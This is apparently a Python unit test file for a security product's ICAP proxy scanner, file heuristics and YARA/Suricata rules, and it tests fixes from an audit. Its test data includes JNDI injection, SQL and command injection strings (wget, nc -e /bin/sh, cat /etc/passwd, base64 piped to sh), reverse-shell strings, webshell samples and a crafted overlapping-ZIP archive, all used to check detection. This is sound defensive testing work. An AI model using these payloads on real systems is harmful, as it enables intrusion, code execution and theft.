"""Web proxy and file rule gaps found by the 2.0 audit of the code no earlier review had read.

Offline only: loopback sockets, harmless stand-ins, no live malware.
"""

from __future__ import annotations

import gzip
import io
from pathlib import Path
import random
import re
import socket
import struct
import sys
import tarfile
import threading
import time
import unittest
from unittest import mock
import zipfile
import zlib

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT / "daemon" / "karamazov-avd"))

import file_heuristics  # noqa: E402
import icap_server  # noqa: E402
from file_heuristics import unpack  # noqa: E402
from icap_server import KaramazovICAPServer, _decode_content, detect_reqmod_exploit  # noqa: E402
from scanner import _EICAR_BYTES, PipelineScanner  # noqa: E402

try:
    import yara as _yara_ext  # type: ignore[import-not-found]
except ImportError:
    _yara_ext = None

YARA_RULES = REPO_ROOT / "daemon" / "rules" / "yara" / "karamazov-malware.yar"
GET = b"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n"
JNDI = b"${jndi:ldap://203.0.113.5/a}"


class TestLongCharacterReferences(unittest.TestCase):
    """A reference with thousands of digits made the request scan fail, and Squid then let the request through."""

    def test_long_reference_does_not_stop_the_scan(self) -> None:
        for filler in (b"&#" + b"1" * 5000, b"&#" + b"0" * 9000 + b";", b"&#x" + b"f" * 9000 + b";", b"%26%23" + b"9" * 5000):
            with self.subTest(filler=filler[:8]):
                self.assertEqual(detect_reqmod_exploit(GET, filler + b" " + JNDI), "reqmod_jndi_injection")
                self.assertIsNone(detect_reqmod_exploit(GET, filler))

    def test_leading_zeros_are_still_decoded(self) -> None:
        self.assertEqual(detect_reqmod_exploit(GET, b"&#" + b"0" * 5000 + b"36;{jndi:ldap://203.0.113.5/a}"),
                         "reqmod_jndi_injection")


class TestOrdinaryRequests(unittest.TestCase):
    """Words of an attack are also English and names of fields."""

    def test_ordinary_text_passes(self) -> None:
        for line, header, body in ((b"/v1/items?fields=name|id", b"", b""), (b"/get?langpair=en|id", b"", b""), (b"/", b"Cookie: cols=name|id|price\r\n", b""),
                                   (b"/", b"Cookie: a=1; id; b=2\r\n", b""), (b"/c", b"", b"text=I+have+a+dog%3B+cat+comes+next+week"),
                                   (b"/s?q=western+union+select+branch", b"", b""), (b"/c", b"", b"text=call+sleep(5)+in+a+loop")):
            with self.subTest(line=line, header=header, body=body):
                self.assertIsNone(detect_reqmod_exploit(b"GET " + line + b" HTTP/1.1\r\nHost: a.example\r\n" + header + b"\r\n", body))

    def test_attacks_are_still_seen(self) -> None:
        for query in (b"id=1%20union%20select%201,2", b"id=1/**/union/**/select/**/a,b/**/from/**/t", b"id=1+union+all+select+null,user()", b"id=1+union+select+name,pass+from+users",
                      b"id=1+and+sleep(5)", b"id=1-sleep(5)", b"id=1%2bsleep(5)", b"h=a;cat+/etc/passwd", b"h=a;wget+http://192.0.2.1/x", b"h=a;curl+192.0.2.1/x", b"h=a;nc+-e+/bin/sh",
                      b"h=192.0.2.1|id", b"h=a%26%26/bin/sh", b"h=a;id", b"h=a;id;", b"h=a|whoami", b"h=a;cat$IFS/etc/passwd", b"h=a;echo+eA==|base64+-d|sh"):
            with self.subTest(query=query):
                expected = "reqmod_sqli" if query.startswith(b"id=") else "reqmod_cmd_injection"
                self.assertEqual(detect_reqmod_exploit(b"GET /?" + query + b" HTTP/1.1\r\nHost: a.example\r\n\r\n"), expected)


class TestScanShortcuts(unittest.TestCase):
    def test_words_looked_for_first_are_in_every_match(self) -> None:
        samples = (b"Invoke-Expression x", b"y.DownloadString(z)", b"DownloadString' (", b"[Convert]::FromBase64String (x)",
                   b"eval( base64_decode ( x", b"new ActiveXObject x", b"WScript.Shell x", b"eval(atob (x", b"powershell IEX x",
                   b"abcdefgh IEX x", b"Runtime.getRuntime().exec (request.getParameter (x", b"new  ProcessBuilder(request.getParameter(x",
                   b"<?php eval(gzinflate(x", b"<?php system($_GET[1])", b"<% eval(Request (x", b"powershell -enc " + b"A" * 80,
                   b"x -w hidden y")
        seen = set()
        for sample in samples:
            for text in (sample, sample.upper(), sample.lower(), b"\xff\n" + sample + b"\xff"):
                for pattern in file_heuristics._NEEDS:
                    found = pattern.search(text.lower()) is not None
                    self.assertEqual(file_heuristics._Text(text).has(pattern), found, (pattern.pattern, text))
                    if found:
                        seen.add(pattern)
        self.assertEqual(seen, set(file_heuristics._NEEDS))


class TestUploadsOfPackedFiles(unittest.TestCase):
    """Half of all photos and archives over 256 KB held a pair such as "|sh" by chance, and were blocked."""

    def test_random_uploads_pass(self) -> None:
        post = b"POST /up HTTP/1.1\r\nContent-Type: image/jpeg\r\n\r\n"
        for seed in range(12):
            self.assertIsNone(detect_reqmod_exploit(post, random.Random(seed).randbytes(256 << 10)), seed)

    def test_an_attack_beside_a_file_is_still_seen(self) -> None:
        photo = random.Random(1).randbytes(50_000)
        part = b'\r\n--b\r\nContent-Disposition: form-data; name="c"\r\n\r\n'
        for kind, body in ((b"multipart/form-data; boundary=b", part + photo + part + b";id\r\n--b--"),
                           (b"application/x-www-form-urlencoded", photo[:300] + b"&c=;id"),
                           (b"image/jpeg", photo + JNDI)):
            with self.subTest(kind):
                self.assertIsNotNone(detect_reqmod_exploit(b"POST / HTTP/1.1\r\nContent-Type: " + kind + b"\r\n\r\n", body))


def raw_deflate(data: bytes) -> bytes:
    stream = zlib.compressobj(wbits=-15)
    return stream.compress(data) + stream.flush()


def head(*codings: str) -> bytes:
    return b"HTTP/1.1 200 OK\r\n" + b"".join(b"Content-Encoding: %s\r\n" % c.encode() for c in codings) + b"\r\n"


class TestEncodedDownloads(unittest.TestCase):
    """Bodies sent with Content-Encoding: deflate, br or zstd were scanned as sent and came back clean."""

    def setUp(self) -> None:
        self.calls: list[dict] = []
        self.servers: list[tuple[KaramazovICAPServer, threading.Thread]] = []

    def tearDown(self) -> None:
        for server, thread in self.servers:
            server.shutdown()
            thread.join(timeout=5)

    def answer(self, res_hdr: bytes, body: bytes, block: bool = True) -> bytes:
        server = KaramazovICAPServer(port=0, scanner=PipelineScanner(), enforcer_sender=self.calls.append, block=block)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        self.servers.append((server, thread))
        http = b"GET /file.bin HTTP/1.1\r\nHost: example.com\r\n\r\n"
        with socket.create_connection(("127.0.0.1", server.server_port), timeout=10) as sock:
            sock.sendall(b"RESPMOD icap://127.0.0.1/respmod ICAP/1.0\r\nHost: 127.0.0.1\r\nAllow: 204\r\nX-Client-IP: 192.0.2.7\r\n"
                         b"Encapsulated: req-hdr=0, res-hdr=%d, res-body=%d\r\n\r\n" % (len(http), len(http) + len(res_hdr))
                         + http + res_hdr + b"%x\r\n" % len(body) + body + b"\r\n0\r\n\r\n")
            sock.shutdown(socket.SHUT_WR)
            out = b""
            while part := sock.recv(65536):
                out += part
        return out

    def test_every_readable_coding_is_unpacked(self) -> None:
        bad, good = b"x" * 40 + _EICAR_BYTES, b"an ordinary page " * 500
        for name, res_hdr, pack in (
            ("gzip", head("gzip"), gzip.compress),
            ("zlib", head("deflate"), zlib.compress),
            ("raw deflate", head("Deflate"), raw_deflate),
            ("two codings", head("deflate, gzip"), lambda d: gzip.compress(zlib.compress(d))),
            ("two header lines", head("deflate", "identity"), zlib.compress),
            ("folded header line", b"HTTP/1.1 200 OK\r\nContent-Encoding:\r\n deflate\r\n\r\n", zlib.compress),
            ("unknown coding is ignored", head("aws-chunked"), bytes),
            ("wrong header", head("gzip"), bytes),
            ("cut off", head("deflate"), lambda d: zlib.compress(d)[:-4]),
            ("wrong checksum", head("gzip"), lambda d: gzip.compress(d)[:-8] + b"\0" * 8),
        ):
            with self.subTest(name):
                self.assertIn(b"403 Forbidden", self.answer(res_hdr, pack(bad)))
                self.assertTrue(self.answer(res_hdr, pack(good)).startswith(b"ICAP/1.0 204"))

    def test_a_coding_that_cannot_be_read_is_never_called_clean(self) -> None:
        for coding in ("br", "zstd", "gzip, br", "gzip, gzip, gzip, gzip"):
            with self.subTest(coding):
                self.assertIn(b"could not be scanned", self.answer(head(coding), b"\x1f\x8b some bytes"))
        self.assertIn(b"could not be scanned", self.answer(head("gzip"), b"\x1f\x8b\x08\xff damaged"))
        self.assertEqual(self.calls, [])  # nothing harmful was found, so the client keeps its connections
        self.assertTrue(self.answer(head("br"), b"some bytes", block=False).startswith(b"ICAP/1.0 204"))  # Monitor mode
        self.assertTrue(self.answer(head("br"), b"").startswith(b"ICAP/1.0 204"))  # for example a 304 answer

    def test_unpacking_is_limited(self) -> None:
        started = time.monotonic()
        for body in (gzip.compress(b"\0" * 3_000_000), gzip.compress(b"") * 100_000):
            bodies, why = _decode_content(head("gzip"), body, 1_000_000)
            self.assertEqual(why, "too large once unpacked")
            self.assertLessEqual(len(bodies[0]), 1_000_000)
        self.assertLess(time.monotonic() - started, 10)

    def test_the_proxy_asks_for_gzip_only(self) -> None:
        conf = (REPO_ROOT / "opnsense-plugin/src/opnsense/service/templates/OPNsense/Karamazov/karamazov-squid-icap.conf").read_text()
        self.assertIn("request_header_access Accept-Encoding deny karamazov_icap_clients\n", conf)
        self.assertIn("request_header_replace Accept-Encoding gzip\n", conf)


class TestPiecesOfFiles(unittest.TestCase):
    """A download in pieces: no piece shows what the whole is."""

    def test_the_proxy_asks_for_whole_files(self) -> None:
        text = (REPO_ROOT / "opnsense-plugin/src/opnsense/service/templates/OPNsense/Karamazov/karamazov-squid-icap.conf").read_text(encoding="utf-8")
        for name in ("Range", "If-Range", "Request-Range"):
            self.assertIn(f"request_header_access {name} deny karamazov_icap_clients\n", text)

    def test_a_piece_is_refused_as_unscanned(self) -> None:
        sent: list[dict] = []
        server = KaramazovICAPServer(port=0, enforcer_sender=sent.append)
        self.addCleanup(server.shutdown)
        for status, refused in ((b"206 Partial Content", True), (b"200 OK", False), (b"404 Not Found", False)):
            message = icap_server._ICAPMessage(
                method="RESPMOD", uri="/", version="ICAP/1.0", headers={"x-client-ip": "192.0.2.9", "allow": "204"},
                req_hdr=b"GET /a.txt HTTP/1.1\r\nHost: a.example\r\n\r\n", res_hdr=b"HTTP/1.1 " + status + b"\r\n\r\n", body=bytearray(b"words"), body_kind="res-body")
            answer = server._judge_respmod(message)
            self.assertEqual(answer is not None, refused, status)
            self.assertIn(b"only a part of a file" if refused else b"", answer or b"")
        self.assertEqual(sent, [])


class TestReverseShellRule(unittest.TestCase):
    """The rule matched /bin/sh next to dup2, ptrace or LD_PRELOAD, which tar, vim, nano and gpg contain."""

    ORDINARY = ((b"/bin/sh", b"dup2"), (b"/bin/sh", b"ptrace", b"dup2"), (b"/bin/sh", b"LD_PRELOAD", b"dup2", b"ptrace"),
                (b"/bin/sh", b"/dev/tcp/*/*", b"dup2"), (b"/dev/tcp/192.0.2.1/4444",))
    SHELLS = ((b"/bin/sh", b"/dev/tcp/192.0.2.1/4444"), (b"/bin/sh", b"/dev/tcp/%s/%d"), (b"/bin/sh -i", b"dup2"))

    def test_condition_needs_more_than_a_common_function(self) -> None:
        rule = YARA_RULES.read_text(encoding="utf-8").split("rule Karamazov_ELF_Backdoor_Reverse_Shell", 1)[1].split("\n}", 1)[0]
        self.assertIn("$bin_sh and ($dev_tcp or ($sh_i and $dup2))", rule)

    def test_ordinary_programs_pass_and_shells_match(self) -> None:
        if _yara_ext is None:
            return  # the condition is checked above
        rules = _yara_ext.compile(filepath=str(YARA_RULES))
        for parts, want in [(p, False) for p in self.ORDINARY] + [(p, True) for p in self.SHELLS]:
            with self.subTest(parts=parts):
                names = [m.rule for m in rules.match(data=b"\x7fELF" + b"\0" * 60 + b"\0".join(parts) + b"\0")]
                self.assertEqual("Karamazov_ELF_Backdoor_Reverse_Shell" in names, want)


class TestDamagedTar(unittest.TestCase):
    def test_member_of_negative_size_ends(self) -> None:
        def header(kind: bytes, size: int) -> bytes:
            info = tarfile.TarInfo("a.txt")
            info.type = kind
            raw = bytearray(info.tobuf(tarfile.GNU_FORMAT))
            raw[124:136] = (b"\xff" if size < 0 else b"\x80") + (size % (1 << 88)).to_bytes(11, "big")
            raw[148:156] = b" " * 8
            raw[148:156] = b"%06o\0 " % sum(raw)
            return bytes(raw)

        first = header(b"0", 0)
        for kind in (b"0", b"Z"):
            # As in a Python without the fix for this.
            with self.subTest(kind=kind), mock.patch.object(tarfile.TarInfo, "_block", lambda _self, n: (n + 511) // 512 * 512):
                self.assertLessEqual(len(unpack(first + header(kind, -512) + b"\0" * 1024).members), file_heuristics.MAX_MEMBERS)


class TestSharedData(unittest.TestCase):
    """Hundreds of files in a ZIP archive that share one long run of packed data that unpacks to nothing."""

    def test_reading_ends_soon_and_the_archive_is_no_ordinary_one(self) -> None:
        body, files = b"\x02\x08\x20\x80\x00" * (4 * 1024 * 1024 // 5), 300
        out, listed = bytearray(), bytearray()
        for i in range(files):  # each one begins with the headers of those behind it
            name = b"%05d.exe" % i
            extra = (files - 1 - i) * 39
            listed += struct.pack("<4sHHHHHHIIIHHHHHII", b"PK\1\2", 20, 20, 0, 8, 0, 0, 0, len(body), 4 << 20, len(name),
                                  0, 0, 0, 0, 0, len(out)) + name
            out += struct.pack("<4sHHHHHIIIHH", b"PK\3\4", 20, 0, 8, 0, 0, 0, len(body), 4 << 20, len(name), extra) + name
        out += body
        data = bytes(out + listed + struct.pack("<4sHHHHIIH", b"PK\5\6", 0, 0, files, files, len(listed), len(out), 0))
        box = unpack(data)
        self.assertLessEqual(box.packed, 0)
        self.assertTrue(box.bomb)
        room, real = [], file_heuristics._zip_pieces
        with mock.patch.object(file_heuristics, "_zip_pieces", lambda d, i, r: room.append(r) or real(d, i, r)):
            list(file_heuristics.member_hashes(data, box))
        self.assertLessEqual(room[-1].packed, 0)

    def test_every_packing_is_read_in_pieces(self) -> None:
        text = random.Random(1).randbytes(1_500_000)
        for kind in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA):
            for content in (text, b"a" * 1_500_000):
                file = io.BytesIO()
                with zipfile.ZipFile(file, "w", kind) as z:
                    z.writestr("a.bin", content)
                self.assertEqual(unpack(file.getvalue()).members[0].data, content, kind)


class TestOwnSuricataRules(unittest.TestCase):
    """Suricata ends an option at every ";", also inside quotes, and then leaves the whole rule out."""

    def test_no_option_contains_a_bare_semicolon(self) -> None:
        text = (REPO_ROOT / "daemon" / "rules" / "suricata" / "karamazov-custom.rules").read_text(encoding="utf-8")
        for rule in (line for line in text.splitlines() if line and not line.startswith("#")):
            for value in re.findall(r'"((?:\\.|[^"\\])*)"', rule):
                self.assertNotRegex(value, r"(?<!\\);", rule[:120])

    def test_every_format_that_is_taken_apart_is_stored(self) -> None:
        text = (REPO_ROOT / "daemon" / "rules" / "suricata" / "karamazov-custom.rules").read_text(encoding="utf-8")
        rules = [line for line in text.splitlines() if "filestore:" in line and not line.startswith("#")]
        for content in ("{|5c|rt", "|1f 8b", "BZh", "|fd|7zXZ|00|", "ustar", "7z|bc af 27 1c|", "Rar!|1a 07|", "MSCF", "|e4 52 5c 7b", "CD001", '".iso"', '".ps1"', '".hta"', "%PDF-"):
            self.assertTrue(any(content in rule for rule in rules), content)
        for rule in rules:  # storing a file is no evidence against anyone
            if "policy-violation" in rule:
                self.assertIn("priority:3;", rule)

    def test_reverse_lookups_of_ipv6_are_no_tunnel(self) -> None:
        text = (REPO_ROOT / "daemon" / "rules" / "suricata" / "karamazov-custom.rules").read_text(encoding="utf-8")
        rule = next(line for line in text.splitlines() if "sid:9100011;" in line)
        self.assertRegex(rule, r'dns\.query;[^"]*content:!"\.ip6\.arpa"; nocase; endswith;')


if __name__ == "__main__":
    unittest.main()
